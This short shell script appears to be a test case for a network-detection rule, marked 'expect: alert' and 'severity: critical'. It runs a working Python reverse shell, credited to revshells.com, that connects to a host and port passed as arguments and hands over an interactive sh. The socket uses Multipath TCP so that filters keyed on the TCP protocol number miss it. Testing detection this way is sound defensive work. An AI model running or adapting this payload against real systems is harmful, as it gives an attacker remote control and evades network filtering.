#!/bin/sh
# @file python-mptcp.sh
# @brief The python shell over a Multipath TCP socket, which is another protocol number and not TCP to whoever filters by protocol.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 #2, with an MPTCP socket
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,subprocess,sys
try:
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM,262)
except OSError:
    sys.exit(77)
s.connect((sys.argv[1],int(sys.argv[2])));subprocess.call(["sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())' "$1" "$2"
